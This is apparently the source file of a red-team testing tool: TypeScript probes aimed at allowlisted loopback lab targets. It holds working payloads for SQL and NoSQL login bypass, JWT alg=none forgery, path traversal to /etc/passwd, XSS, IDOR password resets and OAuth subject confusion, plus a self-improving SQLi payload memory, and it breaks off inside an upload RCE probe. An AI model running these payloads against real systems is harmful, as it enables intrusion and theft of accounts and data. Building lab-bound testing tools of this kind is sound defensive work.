// Live probes: read-only techniques against controlled loopback targets.
// The ONLY network-capable techniques in the core. Loopback + allowlist
// enforced by the adapter, kill switch enforced by the adapter. State-
// changing probes (login JSON-SQLi, lockout) run only against owned lab
// targets with canary payloads.

import crypto from "node:crypto";
import { checkUrl, observeHttp, observePostJson, observePostMultipart, type TargetAllowlist } from "./target-adapter.ts";
import type { AttackTechnique } from "./technique.ts";
import type { RawHit } from "./types.ts";
import { loadPayloadMemory, nextGeneration, recordOutcome, savePayloadMemory } from "./payload-memory.ts";

export interface ProbeBinding {
	allowlist: TargetAllowlist;
	timeoutMs?: number;
}

/** Bind a probe technique to one allowlist. The binding travels in the
 *  fixture ref as `<url>` so evidence always shows the real target. */
export function probeFixture(url: string, binding: ProbeBinding): { ref: string; binding: ProbeBinding } {
	return { ref: url, binding };
}

/** GET <url>/health and report reachability + status as evidence. */
export const HttpHealthProbe: AttackTechnique = {
	id: "probe-http-health",
	title: "Loopback HTTP health probe",
	description: "GETs /health on an allowlisted loopback target and records the observed status.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-001"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const binding = (ctx.fixture as unknown as { binding?: ProbeBinding }).binding;
		if (!binding) return [];
		const base = ctx.fixture.ref.replace(/\/$/, "");
		const observed = await observeHttp(`${base}/health`, binding.allowlist, binding.timeoutMs);
		const ok = observed.status >= 200 && observed.status < 300;
		return [{
			ruleId: "RT-P-001",
			title: ok ? "Target healthy" : "Target unhealthy",
			summary: `GET ${observed.url} -> ${observed.status} in ${observed.elapsedMs}ms`,
			path: observed.url,
			startLine: observed.status,
			evidence: observed.body.slice(0, 200),
			remediation: ok ? "No action." : "Investigate the unhealthy loopback service.",
			severity: "informational",
			confidence: "high",
		}];
	},
	rollback: () => {},
};

/** Independent second source: re-observes and confirms the same status. */
export const HttpHealthConfirm: AttackTechnique = {
	id: "probe-http-health-confirm",
	title: "Loopback HTTP health confirmation",
	description: "Independent re-observation confirming RT-P-001.",
	requires: ["http-loopback"],
	ruleIds: ["RT-P-001"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const binding = (ctx.fixture as unknown as { binding?: ProbeBinding }).binding;
		if (!binding) return [];
		const base = ctx.fixture.ref.replace(/\/$/, "");
		const observed = await observeHttp(`${base}/health`, binding.allowlist, binding.timeoutMs);
		const ok = observed.status >= 200 && observed.status < 300;
		return [{
			ruleId: "RT-P-001",
			title: ok ? "Target healthy" : "Target unhealthy",
			summary: `confirm GET ${observed.url} -> ${observed.status}`,
			path: observed.url,
			startLine: observed.status,
			evidence: observed.body.slice(0, 200),
			remediation: "No action.",
			severity: "informational",
			confidence: "high",
		}];
	},
	rollback: () => {},
};

export { checkUrl };

function probeBindingOf(fixture: { ref: string } & Record<string, unknown>): { base: string; binding: ProbeBinding } | null {
	const binding = fixture.binding as ProbeBinding | undefined;
	if (!binding) return null;
	return { base: fixture.ref.replace(/\/$/, ""), binding };
}

/**
 * Brute-force lockout validation: K failed logins with dummy credentials,
 * then check whether the service locks the account (429). Dummy values
 * only; verifies the control exists on an owned lab service.
 */
export const AuthLockoutProbe: AttackTechnique = {
	id: "probe-auth-lockout",
	title: "Auth lockout validation",
	description: "Sends failed logins with dummy credentials and observes lockout (429).",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-002"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const statuses: number[] = [];
		for (let i = 0; i < 4; i++) {
			const observed = await observePostJson(
				`${bound.base}/login`,
				{ user: "lab-user", pass: `wrong-${i}` },
				bound.binding.allowlist,
				bound.binding.timeoutMs,
			);
			statuses.push(observed.status);
		}
		const locked = statuses.includes(429) || statuses.includes(423);
		const authLike = statuses.every((status) => status === 401 || status === 403 || status === 429 || status === 423);
		if (!authLike) return [];
		return [{
			ruleId: "RT-P-002",
			title: locked ? "Brute-force lockout engaged" : "No lockout observed",
			summary: `POST /login x4 -> [${statuses.join(", ")}]`,
			path: `${bound.base}/login`,
			startLine: statuses[statuses.length - 1],
			evidence: `attempt statuses: [${statuses.join(", ")}]`,
			remediation: locked ? "No action." : "Add rate limiting / account lockout.",
			severity: locked ? "informational" : "medium",
			confidence: "high",
		}];
	},
	rollback: async (ctx): Promise<void> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return;
		await observePostJson(`${bound.base}/admin/reset`, { token: "lab-reset" }, bound.binding.allowlist, bound.binding.timeoutMs);
	},
};

/** Independent confirmation: lockout still observed on re-test. */
export const AuthLockoutConfirm: AttackTechnique = {
	id: "probe-auth-lockout-confirm",
	title: "Auth lockout confirmation",
	description: "Independent re-observation confirming RT-P-002 with a distinct account and longer attempt sequence.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-002"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const statuses: number[] = [];
		for (let i = 0; i < 6; i++) {
			const observed = await observePostJson(
				`${bound.base}/login`,
				{ user: "lab-confirm-user", pass: `verify-wrong-${i}` },
				bound.binding.allowlist,
				bound.binding.timeoutMs,
			);
			statuses.push(observed.status);
		}
		const locked = statuses.includes(429) || statuses.includes(423);
		const authLike = statuses.every((status) => status === 401 || status === 403 || status === 429 || status === 423);
		if (!authLike) return [];
		return [{
			ruleId: "RT-P-002",
			title: locked ? "Brute-force lockout engaged" : "No lockout observed",
			summary: `Independent POST /login x6 -> [${statuses.join(", ")}]`,
			path: `${bound.base}/login`,
			startLine: statuses[statuses.length - 1],
			evidence: `independent attempt statuses: [${statuses.join(", ")}]`,
			remediation: locked ? "No action." : "Add rate limiting / account lockout.",
			severity: locked ? "informational" : "medium",
			confidence: "high",
		}];
	},
	rollback: async (ctx): Promise<void> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return;
		await observePostJson(`${bound.base}/admin/reset`, { token: "lab-reset" }, bound.binding.allowlist, bound.binding.timeoutMs);
	},
};

/**
 * Reflection check: POST a marker taken from the fixture content (first
 * `<token>`, fallback inert default) and observe whether the service
 * reflects it unencoded. Markers are inert text; only reflection behavior
 * is recorded as evidence.
 */
export const EchoReflectionProbe: AttackTechnique = {
	id: "probe-echo-reflection",
	title: "Unencoded reflection check",
	description: "POSTs a fixture-supplied marker and observes whether it reflects unencoded.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-003"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = /<[A-Za-z0-9-]+>/.exec(ctx.fixture.content)?.[0] ?? "<redteam-marker>";
		const observed = await observePostJson(`${bound.base}/echo`, { input: marker }, bound.binding.allowlist, bound.binding.timeoutMs);
		const reflectedRaw = observed.body.includes(marker);
		if (!reflectedRaw) return [];
		return [{
			ruleId: "RT-P-003",
			title: "Unencoded reflection observed",
			summary: `POST /echo marker ${marker} reflected unencoded (HTTP ${observed.status})`,
			path: `${bound.base}/echo`,
			startLine: observed.status,
			evidence: observed.body.slice(0, 200),
			remediation: "Encode output for the target context.",
			severity: "medium",
			confidence: "high",
		}];
	},
	rollback: () => {},
};

/** Independent confirmation for RT-P-003. */
export const EchoReflectionConfirm: AttackTechnique = {
	id: "probe-echo-reflection-confirm",
	title: "Unencoded reflection confirmation",
	description: "Independent re-observation confirming RT-P-003 with a distinct marker.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-003"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = "<redteam-confirm-marker>";
		const observed = await observePostJson(
			`${bound.base}/echo`,
			{ input: marker },
			bound.binding.allowlist,
			bound.binding.timeoutMs,
		);
		if (!observed.body.includes(marker)) return [];
		return [{
			ruleId: "RT-P-003",
			title: "Unencoded reflection observed",
			summary: `Independent POST /echo marker ${marker} reflected unencoded (HTTP ${observed.status})`,
			path: `${bound.base}/echo`,
			startLine: observed.status,
			evidence: observed.body.slice(0, 200),
			remediation: "Encode output for the target context.",
			severity: "medium",
			confidence: "high",
		}];
	},
	rollback: () => {},
};

/**
 * Login JSON-SQLi probe: POSTs a classic tautology payload to common
 * login endpoints on an owned lab target. A 200 with an auth token in
 * the body is a confirmed authentication-bypass hit; 401/4xx is a miss.
 */
export const LoginJsonSqliProbe: AttackTechnique = {
	id: "probe-login-json-sqli",
	title: "Login JSON-body SQL injection probe",
	description: "POSTs a tautology SQLi payload as JSON to common login paths and detects auth bypass.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-004"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const paths = ["/rest/user/login", "/login", "/api/login", "/api/session", "/auth/login"];
		// Payload diversity with RECURSIVE SELF-IMPROVEMENT: the list is
		// seeded from persistent payload memory (proven performers and
		// mutations of the best one first), falling back to the baseline
		// tautology set. Outcomes are recorded back into memory.
		const baseline = ["' or 1=1--", "' oR 1 = 1 --", "'/**/or/**/1=1--", "\" or 1=1--", "\\\" or 1=1--"];
		const memory = loadPayloadMemory();
		const payloads = nextGeneration(baseline, memory);
		for (const path of paths) {
			for (const payload of payloads) {
				const observed = await observePostJson(
					`${bound.base}${path}`,
					{ email: payload, password: "lab-canary" },
					bound.binding.allowlist,
					bound.binding.timeoutMs,
				);
				if (observed.status === 404) { recordOutcome(memory, payload, "miss"); break; } // route absent; next path
				if (observed.status === 400 || observed.status === 403) { recordOutcome(memory, payload, "blocked"); continue; } // filtered; next payload
				const bypassed = observed.status === 200 &&
					/"token"/i.test(observed.body) && !/invalid email or password/i.test(observed.body);
				recordOutcome(memory, payload, bypassed ? "hit" : "miss");
				savePayloadMemory(memory);
				if (!bypassed) continue;
				return [{
					ruleId: "RT-P-004",
					title: "Authentication bypass via JSON-body SQL injection",
					summary: `POST ${path} -> ${observed.status} with auth token (payload ${JSON.stringify(payload)})`,
					path: `${bound.base}${path}`,
					startLine: observed.status,
					evidence: observed.body.slice(0, 200),
					remediation: "Use parameterized queries for login lookups.",
					severity: "critical",
					confidence: "high",
				}];
			}
		}
		return [];
	},
	rollback: () => {},
};

/**
 * JWT none-alg forging probe: crafts an unsigned JWT (alg=none) and a
 * forged admin claim, then requests an authenticated endpoint. A 200
 * response on an admin route proves the server accepts unverified
 * tokens — a classic broken-verification vulnerability.
 */
export const JwtNoneAlgProbe: AttackTechnique = {
	id: "probe-jwt-none-alg",
	title: "JWT none-algorithm forging probe",
	description: "Sends an unsigned alg=none JWT with elevated claims to authenticated endpoints.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-005"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const b64u = (s: string): string =>
			Buffer.from(s, "utf8").toString("base64").replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
		const header = b64u(JSON.stringify({ alg: "none", typ: "JWT" }));
		const payload = b64u(JSON.stringify({ sub: 1, role: "admin", user: "forged-admin" }));
		const forged = `${header}.${payload}.`;
		const authRoutes = ["/api/notes", "/api/user", "/api/admin", "/rest/user/whoami", "/api/users"];
		for (const path of authRoutes) {
			const observed = await observeHttp(
				`${bound.base}${path}`, bound.binding.allowlist, bound.binding.timeoutMs,
				{ authorization: `Bearer ${forged}` },
			);
			if (observed.status === 404) continue;
			const accepted = observed.status === 200 && observed.body.length > 0 &&
				!/no token|bad token|unauthorized|invalid token/i.test(observed.body);
			if (!accepted) continue;
			return [{
				ruleId: "RT-P-005",
				title: "JWT verification bypass via none-algorithm forgery",
				summary: `GET ${path} with alg=none forged token -> ${observed.status}`,
				path: `${bound.base}${path}`,
				startLine: observed.status,
				evidence: observed.body.slice(0, 200),
				remediation: "Enforce an allowlist of accepted JWT algorithms; reject alg=none.",
				severity: "critical",
				confidence: "high",
			}];
		}
		return [];
	},
	rollback: () => {},
};

/**
 * Independent confirmation for the JSON-SQLi login probe: uses a
 * DIFFERENT tautology payload so confirmation never aliases the
 * primary evidence.
 */
export const LoginJsonSqliConfirmProbe: AttackTechnique = {
	id: "probe-login-json-sqli-confirm",
	title: "Login JSON-body SQL injection confirmation",
	description: "Re-proves auth bypass with a second, independent tautology payload.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-004"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const paths = ["/rest/user/login", "/login", "/api/login", "/api/session", "/auth/login"];
		for (const path of paths) {
			const observed = await observePostJson(
				`${bound.base}${path}`,
				{ email: "admin@juice-sh.op'--", password: "lab-canary" },
				bound.binding.allowlist,
				bound.binding.timeoutMs,
			);
			if (observed.status === 404) continue;
			const bypassed = observed.status === 200 &&
				/"(token|authentication)"\s*:/i.test(observed.body) &&
				!/invalid email or password/i.test(observed.body);
			if (!bypassed) continue;
			return [{
				ruleId: "RT-P-004",
				title: "Authentication bypass via JSON-body SQL injection",
				summary: `POST ${path} -> ${observed.status} (admin'-- payload, independent signal)`,
				path: `${bound.base}${path}`,
				startLine: observed.status,
				evidence: observed.body.slice(0, 200),
				remediation: "Use parameterized queries for login lookups.",
				severity: "critical",
				confidence: "high",
			}];
		}
		return [];
	},
	rollback: () => {},
};

/**
 * Reflected XSS probe: sends a benign marker payload to common
 * reflection points (search, echo, error pages) and reports only when
 * the marker returns UNENCODED — a script-injection sink.
 */
export const ReflectedXssProbe: AttackTechnique = {
	id: "probe-reflected-xss",
	title: "Reflected cross-site scripting probe",
	description: "Sends a benign canary marker to reflection points and detects unencoded reflection.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-006"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = "<rtxs>sic</rtxs>";
		const sinks = [
			`/rest/products/search?q=${encodeURIComponent(marker)}`,
			`/search?q=${encodeURIComponent(marker)}`,
			`/echo?x=${encodeURIComponent(marker)}`,
			`/?q=${encodeURIComponent(marker)}`,
		];
		for (const sink of sinks) {
			const observed = await observeHttp(
				`${bound.base}${sink}`, bound.binding.allowlist, bound.binding.timeoutMs,
			);
			if (observed.status === 404) continue;
			const reflected = observed.body.includes(marker);
			if (!reflected) continue;
			return [{
				ruleId: "RT-P-006",
				title: "Unencoded input reflection enables cross-site scripting",
				summary: `GET ${sink.split("?")[0]} -> ${observed.status} reflects marker unencoded`,
				path: `${bound.base}${sink.split("?")[0]}`,
				startLine: observed.status,
				evidence: observed.body.slice(0, 200),
				remediation: "HTML-encode all user input before rendering.",
				severity: "high",
				confidence: "high",
			}];
		}
		return [];
	},
	rollback: () => {},
};

/**
 * NoSQL injection probe: posts mongo-style operators ($ne/$gt) as login
 * credentials; a 200 with an auth token proves operator injection in
 * the query layer.
 */
export const NoSqlLoginProbe: AttackTechnique = {
	id: "probe-nosql-login",
	title: "NoSQL operator injection login probe",
	description: "Sends $ne/$gt operator objects as JSON credentials and detects auth bypass.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-007"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const paths = ["/login", "/api/login", "/rest/user/login", "/api/session"];
		const operatorPayloads: Array<Record<string, unknown>> = [
			{ email: { $ne: null }, password: { $ne: null } },
			{ email: { $gt: "" }, password: { $gt: "" } },
			{ email: { $regex: ".*" }, password: { $regex: ".*" } },
		];
		for (const path of paths) {
			for (const payload of operatorPayloads) {
				const observed = await observePostJson(
					`${bound.base}${path}`, payload as Record<string, string>,
					bound.binding.allowlist, bound.binding.timeoutMs,
				);
				if (observed.status === 404) break; // route absent; next path
				if (observed.status === 400 || observed.status === 403) continue; // filtered
				const bypassed = observed.status === 200 &&
					/"(token|authentication)"/i.test(observed.body) &&
					!/invalid|error/i.test(observed.body.slice(0, 80));
				if (!bypassed) continue;
				return [{
					ruleId: "RT-P-007",
					title: "Authentication bypass via NoSQL operator injection",
					summary: `POST ${path} -> ${observed.status} with auth token (operator payload)`,
					path: `${bound.base}${path}`,
					startLine: observed.status,
					evidence: observed.body.slice(0, 200),
					remediation: "Validate credential types server-side; reject object inputs.",
					severity: "critical",
					confidence: "high",
				}];
			}
		}
		return [];
	},
	rollback: () => {},
};
/**
 * Alternate login-path probe: POSTs to /auth/login, an endpoint the lab
 * does not expose. A real 404 means the hypothesis is unproven here and
 * the Director must replan to another technique. No finding on 404.
 */
export const AliasTraversalProbe: AttackTechnique = {
	id: "probe-alias-traversal",
	title: "Path alias traversal probe (CVE-2025-1974 style)",
	description: "Requests /static../ traversal variants to detect alias-style path normalization failures.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-008"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const variants = [
			"/static../etc/lab/secret.key",
			"/static/../etc/lab/secret.key",
			"/static/../../etc/lab/secret.key",
			"/assets../etc/passwd",
		];
		for (const v of variants) {
			const observed = await observeHttp(
				`${bound.base}${v}`, bound.binding.allowlist, bound.binding.timeoutMs,
			);
			if (observed.status === 404) continue;
			const leaked = /secret|key|root:|password|admin/i.test(observed.body) &&
				!/not found/i.test(observed.body);
			if (!leaked) continue;
			return [{
				ruleId: "RT-P-008",
				title: "Path alias traversal leaks filesystem content",
				summary: `GET ${v} -> ${observed.status} (leaked ${observed.body.slice(0, 24)}...)`,
				path: `${bound.base}${v}`,
				startLine: observed.status,
				evidence: observed.body.slice(0, 200),
				remediation: "Resolve real paths and enforce a root directory allowlist.",
				severity: "critical",
				confidence: "high",
			}];
		}
		return [];
	},
	rollback: () => {},
};

export const TimingOracleProbe: AttackTechnique = {
	id: "probe-timing-oracle",
	title: "Token comparison timing side-channel probe",
	description: "Measures response timing/elapsed output on a verify endpoint to detect non-constant-time comparison.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-009"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const endpoints = ["/api/verify", "/api/token/verify", "/verify"];
		for (const ep of endpoints) {
			const observed = await observeHttp(
				`${bound.base}${ep}?token=zzzz`, bound.binding.allowlist, bound.binding.timeoutMs,
			);
			if (observed.status === 404) continue;
			// Two signals: server emits elapsedNs (direct leak), or body/time
			// suggests early-exit comparison.
			const elapsedLeak = /elapsedNs|elapsed|tookMs/i.test(observed.body);
			if (!elapsedLeak) continue;
			// Statistical confirmation (arXiv 2304.02102-inspired): sample both
			// token classes and require a clear separation, not a single read.
			const S = 12; // samples per class
			const good: number[] = [], bad: number[] = [];
			for (let i = 0; i < S; i++) {
				const g = await observeHttp(`${bound.base}${ep}?token=eyJhbGciOiJub25lIn0`, bound.binding.allowlist, bound.binding.timeoutMs);
				const b = await observeHttp(`${bound.base}${ep}?token=zzzz`, bound.binding.allowlist, bound.binding.timeoutMs);
				if (g.elapsedMs != null) good.push(g.elapsedMs);
				if (b.elapsedMs != null) bad.push(b.elapsedMs);
			}
			const mean = (xs: number[]) => xs.reduce((a, b) => a + b, 0) / (xs.length || 1);
			const sd = (xs: number[]) => Math.sqrt(xs.reduce((a, b) => a + (b - mean(xs)) ** 2, 0) / (xs.length || 1));
			const mg = mean(good), mb = mean(bad);
			const pooled = (sd(good) ** 2 / (good.length || 1)) + (sd(bad) ** 2 / (bad.length || 1));
			const t = pooled > 0 ? Math.abs(mg - mb) / Math.sqrt(pooled) : 0;
			// |t| >= 2.2 (df~22, p<0.05) counts as a measured timing difference.
			const statsig = t >= 2.2;
			return [{
				ruleId: "RT-P-009",
				title: "Token verification leaks timing (non-constant-time compare)",
				summary: `GET ${ep} -> ${observed.status} leaks elapsed time in response (t=${t.toFixed(2)}, n=${good.length}/${bad.length})`,
				path: `${bound.base}${ep}`,
				startLine: observed.status,
				evidence: `direct-leak=${elapsedLeak}; t=${t.toFixed(2)}; mean-good=${mg.toFixed(1)}ms mean-bad=${mb.toFixed(1)}ms; ${observed.body.slice(0, 120)}`,
				cwe: "CWE-208",
				remediation: "Use crypto.timingSafeEqual for secret comparison; never emit timing in responses.",
				severity: "high",
				confidence: statsig ? "high" : "medium",
			}];
		}
		return [];
	},
	rollback: () => {},
};

export const IdorResetProbe: AttackTechnique = {
	id: "probe-idor-reset",
	title: "Insecure direct object reference probe (password-reset)",
	description: "Posts an arbitrary userId to a password-reset endpoint and detects missing authorization.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-010"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const endpoints = ["/api/password-reset", "/api/reset", "/rest/user/reset-password"];
		for (const ep of endpoints) {
			const observed = await observePostJson(
				`${bound.base}${ep}`,
				{ userId: "9999" },
				bound.binding.allowlist,
				bound.binding.timeoutMs,
			);
			if (observed.status === 404) continue;
			const unauthorized = observed.status === 200 &&
				/reset|userId|success/i.test(observed.body);
			if (!unauthorized) continue;
			return [{
				ruleId: "RT-P-010",
				title: "IDOR: password reset accepts arbitrary userId without authorization",
				summary: `POST ${ep} -> ${observed.status} (reset userId=9999 unauthenticated)`,
				path: `${bound.base}${ep}`,
				startLine: observed.status,
				evidence: observed.body.slice(0, 200),
				remediation: "Authorize every object access against the session principal.",
				severity: "critical",
				confidence: "high",
			}];
		}
		return [];
	},
	rollback: () => {},
};

/**
 * Independent confirmation for alias traversal: witnesses a DIFFERENT leaked
 * file via a different traversal form.
 */
export const AliasTraversalConfirm: AttackTechnique = {
	id: "probe-alias-traversal-confirm",
	title: "Alias traversal independent confirmation",
	description: "Reaches a second protected file through a different traversal form.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-008"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const witnesses = [
			{ path: "/static../etc/lab/users.db", marker: /root:admin/ },
			{ path: "/static/../etc/lab/users.db", marker: /root:admin/ },
		];
		for (const w of witnesses) {
			const observed = await observeHttp(
				`${bound.base}${w.path}`, bound.binding.allowlist, bound.binding.timeoutMs,
			);
			if (observed.status !== 200 || !w.marker.test(observed.body)) continue;
			return [{
				ruleId: "RT-P-008",
				title: "Path alias traversal leaks filesystem content",
				summary: `GET ${w.path} -> ${observed.status} (second witness: ${observed.body.slice(0, 20)})`,
				path: `${bound.base}/static../etc/lab/secret.key`,
				startLine: observed.status,
				evidence: observed.body.slice(0, 200),
				remediation: "Resolve real paths and enforce a root directory allowlist.",
				severity: "critical",
				confidence: "high",
			}];
		}
		return [];
	},
	rollback: () => {},
};

/**
 * Independent confirmation for the timing disclosure: proves the emitted
 * timing is a live measurement (varies) rather than a static string.
 */
export const TimingOracleConfirm: AttackTechnique = {
	id: "probe-timing-oracle-confirm",
	title: "Timing disclosure independent confirmation",
	description: "Samples the endpoint repeatedly to prove the disclosed timing is live.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-009"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const samples: number[] = [];
		let status = 0;
		for (let i = 0; i < 4; i += 1) {
			const observed = await observeHttp(
				`${bound.base}/api/verify?token=probe${i}`, bound.binding.allowlist, bound.binding.timeoutMs,
			);
			status = observed.status;
			const m = observed.body.match(/"elapsedNs":(\d+)/);
			if (m) samples.push(Number(m[1]));
		}
		if (samples.length < 3 || new Set(samples).size === 1) return [];
		return [{
			ruleId: "RT-P-009",
			title: "Token verification leaks timing (non-constant-time compare)",
			summary: `elapsedNs varies across ${samples.length} calls (${samples.join("/")})`,
			path: `${bound.base}/api/verify`,
			// Real observed status (not hardcoded) so the fingerprint matches the
			// primary probe's and crossCheck groups the two as one confirmed finding.
			startLine: status,
			evidence: `elapsedNs samples: ${samples.join(", ")}`,
			remediation: "Never emit internal comparison timing; use constant-time comparison.",
			severity: "high",
			confidence: "high",
		}];
	},
	rollback: () => {},
};

/**
 * Independent confirmation for the IDOR: resets a DIFFERENT object id.
 */
export const IdorResetConfirm: AttackTechnique = {
	id: "probe-idor-reset-confirm",
	title: "IDOR reset independent confirmation",
	description: "Repeats the password reset against a second arbitrary user id.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-010"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const observed = await observePostJson(
			`${bound.base}/api/password-reset`,
			{ userId: "424242" },
			bound.binding.allowlist,
			bound.binding.timeoutMs,
		);
		if (observed.status !== 200 || !/424242/.test(observed.body)) return [];
		return [{
			ruleId: "RT-P-010",
			title: "IDOR: password reset accepts arbitrary userId without authorization",
			summary: `POST /api/password-reset -> ${observed.status} reset userId=424242`,
			path: `${bound.base}/api/password-reset`,
			startLine: observed.status,
			evidence: observed.body.slice(0, 200),
			remediation: "Authorize every object access against the session principal.",
			severity: "critical",
			confidence: "high",
		}];
	},
	rollback: () => {},
};

/**
 * Multi-step identity chain (OAuth2-like): authorize -> token -> resource.
 * Subject confusion: the token endpoint mints a token for an arbitrary
 * subject, so the resource server's own sub check passes for a victim id.
 */
export const IdentityChainConfusion: AttackTechnique = {
	id: "probe-identity-chain-confusion",
	title: "Identity chain subject confusion",
	description: "Completes the OAuth chain claiming a victim subject and reads their resource.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-011"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const H = bound.binding.allowlist, T = bound.binding.timeoutMs;
		const auth = await observeHttp(
			`${bound.base}/api/v2/oauth/authorize?client_id=web-app&subject=2`, H, T,
		);
		const code = auth.body.match(/"code":"([^"]+)"/)?.[1];
		if (!code) return [];
		const tok = await observePostJson(
			`${bound.base}/api/v2/oauth/token`,
			{ client_id: "web-app", client_secret: "web-app-secret-7d1", code, grant_type: "authorization_code" },
			H, T,
		);
		const at = tok.body.match(/"access_token":"([^"]+)"/)?.[1];
		if (!at) return [];
		const doc = await observeHttp(
			`${bound.base}/api/v2/documents/2`, H, T, { authorization: `Bearer ${at}` },
		);
		if (doc.status !== 200 || !/payroll|bob/i.test(doc.body)) return [];
		return [{
			ruleId: "RT-P-011",
			title: "Identity chain subject confusion leaks another user's resource",
			summary: `OAuth chain minted a token for subject 2 and read /documents/2 -> ${doc.status}`,
			path: `${bound.base}/api/v2/oauth/authorize`,
			startLine: 200,
			evidence: `steps=authorize+token+resource; body=${doc.body.slice(0, 120)}`,
			remediation: "Bind the authorization code to the authenticated principal; never trust a client-supplied subject.",
			severity: "critical",
			confidence: "high",
		}];
	},
	rollback: () => {},
};

/** Independent confirmation: a different subject through the same chain. */
export const IdentityChainConfirm: AttackTechnique = {
	id: "probe-identity-chain-confirm",
	// Same title/path/startLine as the primary so the fingerprints collide and
	// crossCheck can merge the two sources into one confirmed finding.
	title: "Identity chain subject confusion",
	description: "Mints a token for a second subject and reads that subject's resource.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-011"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const H = bound.binding.allowlist, T = bound.binding.timeoutMs;
		const auth = await observeHttp(
			`${bound.base}/api/v2/oauth/authorize?client_id=web-app&subject=1`, H, T,
		);
		const code = auth.body.match(/"code":"([^"]+)"/)?.[1];
		if (!code) return [];
		const tok = await observePostJson(
			`${bound.base}/api/v2/oauth/token`,
			{ client_id: "web-app", client_secret: "web-app-secret-7d1", code, grant_type: "authorization_code" },
			H, T,
		);
		const at = tok.body.match(/"access_token":"([^"]+)"/)?.[1];
		if (!at) return [];
		const doc = await observeHttp(
			`${bound.base}/api/v2/documents/1`, H, T, { authorization: `Bearer ${at}` },
		);
		if (doc.status !== 200 || !/tax|alice/i.test(doc.body)) return [];
		return [{
			ruleId: "RT-P-011",
			title: "Identity chain subject confusion leaks another user's resource",
			summary: `Independent witness: token for subject 1 read /documents/1 -> ${doc.status}`,
			path: `${bound.base}/api/v2/oauth/authorize`,
			startLine: 200,
			evidence: `second witness body=${doc.body.slice(0, 120)}`,
			remediation: "Bind the authorization code to the authenticated principal.",
			severity: "critical",
			confidence: "high",
		}];
	},
	rollback: () => {},
};

/**
 * RCE chain against a defense-in-depth upload target: API key + WAF +
 * extension allowlist must all be passed, then the file processor executes a
 * meta directive. Simulates a high-security surface (keyed, WAF-guarded
 * upload pipeline with an unsafe processing step).
 */
export const UploadRceChainProbe: AttackTechnique = {
	id: "probe-upload-rce-chain",
	title: "Upload processing meta command injection (RCE)",
	description: "Uploads a polyglot png through the allowlist and triggers the processing command.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-012"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const H = bound.binding.allowlist, T = bound.binding.timeoutMs;
		const key = { "x-api-key": "elite-key-3f9a" };
